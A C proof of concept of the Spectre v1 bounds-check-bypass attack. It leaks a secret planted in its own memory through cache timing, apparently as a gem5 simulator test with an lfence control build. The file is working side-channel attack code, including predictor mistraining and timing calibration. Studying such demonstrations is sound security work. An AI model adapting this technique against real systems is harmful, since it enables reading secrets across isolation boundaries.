/*
 * Spectre v1 (bounds check bypass) against this program's own memory.
 * The program plants a secret, never reads it through the normal path,
 * and tries to recover it from cache timing.
 *
 *   gcc -O1 -static            -> vulnerable victim
 *   gcc -O1 -static -DFENCE    -> lfence after the bounds check (control)
 */
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <x86intrin.h>

/*
 * Distance between probe slots: one page plus one cache line. Prefetchers do not
 * cross pages, so neighbours stay cold, and the extra line puts each slot in its
 * own cache set. With exactly 4096 all slots share a few sets, and measuring
 * them evicts the leaked one before its turn.
 */
#define LINE (4096 + 64)
#ifndef TRIES
#define TRIES 8
#endif

static const char secret[] = "GEM5-SPECTRE-OK!";
/* Separate cache lines on purpose: flushing the bound must not evict the array. */
static struct {
    volatile unsigned size __attribute__((aligned(128)));
    uint8_t data[16] __attribute__((aligned(128)));
} box __attribute__((aligned(128))) = {16, {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16}};
#define array1 box.data
#define array1_size box.size
static uint8_t probe[256 * LINE] __attribute__((aligned(4096)));
static volatile uint8_t sink;
static uint32_t rng = 1;

/*
 * v * LINE (65 * 64) without touching the CPU flags. gem5 makes a constant `shl`
 * read the old flags, which here come from the bounds check, so the leaking load
 * would wait for the very check it has to outrun. Real CPUs have no such
 * dependency. Build with -DUSE_SHIFT to see the leak disappear on gem5.
 */
static inline size_t slot(size_t v)
{
#ifdef USE_SHIFT
    return v * LINE;
#else
    size_t t;
    _Static_assert(LINE == 65 * 64, "slot() is written for this spacing");
    __asm__("lea (,%0,8), %1\n\tlea (%0,%1,8), %0\n\t" /* v * 65 */
            "lea (,%0,8), %0\n\tlea (,%0,8), %0"        /* * 64 */
            : "+r"(v), "=&r"(t));
    return v;
#endif
}

__attribute__((noinline)) static void victim(size_t x)
{
    if (x < array1_size) {
#ifdef FENCE
        _mm_lfence();
#endif
        sink &= probe[slot(array1[x])];
    }
}

static inline uint64_t time_read(volatile uint8_t *p)
{
    _mm_mfence();
    _mm_lfence();
    uint64_t t = __rdtsc();
    _mm_lfence();
    (void)*p;
    _mm_lfence();
    return __rdtsc() - t;
}

/* Midpoint between a cached and a flushed read, measured on this machine. */
static uint64_t calibrate(uint64_t *hit, uint64_t *miss)
{
    *hit = *miss = 0;
    for (int i = 0; i < 64; i++) {
        (void)*(volatile uint8_t *)&probe[0];
        *hit += time_read(&probe[0]);
        _mm_clflush(&probe[0]);
        *miss += time_read(&probe[0]);
    }
    *hit /= 64;
    *miss /= 64;
    return (*hit + *miss) / 2;
}

static int leak(size_t target, uint64_t limit, int hits[256])
{
    int best = 0;

    memset(hits, 0, 256 * sizeof(int));
    for (int t = 0; t < TRIES; t++) {
        size_t safe = t % 16;
        for (int i = 0; i < 256; i++)
            _mm_clflush(&probe[i * LINE]);

        for (int j = 29; j >= 0; j--) {
            _mm_clflush((void *)&array1_size);
            for (volatile int z = 0; z < 100; z++)
                ;
            /* Attack on a pseudo-random 1 call in 8 and always on the last one: a modern
             * predictor learns a fixed rhythm and then never mispredicts. No branch
             * here, so the choice itself leaves no trace in the branch history. */
            rng = rng * 1103515245 + 12345;
            size_t mask = -(size_t)((((rng >> 16) & 7) == 0) | (j == 0));
            size_t x = safe ^ (mask & (target ^ safe));
            victim(x);
        }

        for (int i = 0; i < 256; i++) {
            int k = (i * 167 + 13) & 255;
            if (time_read(&probe[k * LINE]) < limit && k != array1[safe])
                hits[k]++;
        }
    }
    for (int i = 1; i < 256; i++)
        if (hits[i] > hits[best])
            best = i;
    return hits[best] ? best : -1;
}

int main(void)
{
    uint64_t hit, miss;
    int right = 0, n = sizeof(secret) - 1;

    memset(probe, 1, sizeof(probe)); /* give every slot its own physical page */
    uint64_t limit = calibrate(&hit, &miss);
    printf("SPECTRE cached=%lu flushed=%lu limit=%lu\n", hit, miss, limit);

    for (int i = 0; i < n; i++) {
        int hits[256], c = leak((size_t)(secret + i) - (size_t)array1, limit, hits);
        int noise = 0;
        for (int k = 0; k < 256; k++)
            noise += hits[k] > 0 && k != (uint8_t)secret[i];
        right += c == secret[i];
        printf("SPECTRE byte %2d: got %3d '%c' score %d/%d, right byte %d/%d, %d wrong slots hit %s\n", i, c,
               c > 31 && c < 127 ? c : '?', c < 0 ? 0 : hits[c], TRIES,
               hits[(uint8_t)secret[i]], TRIES, noise, c == secret[i] ? "LEAKED" : "no");
        fflush(stdout);
    }
    printf("SPECTRE RESULT %d/%d bytes recovered\n", right, n);
    return 0;
}
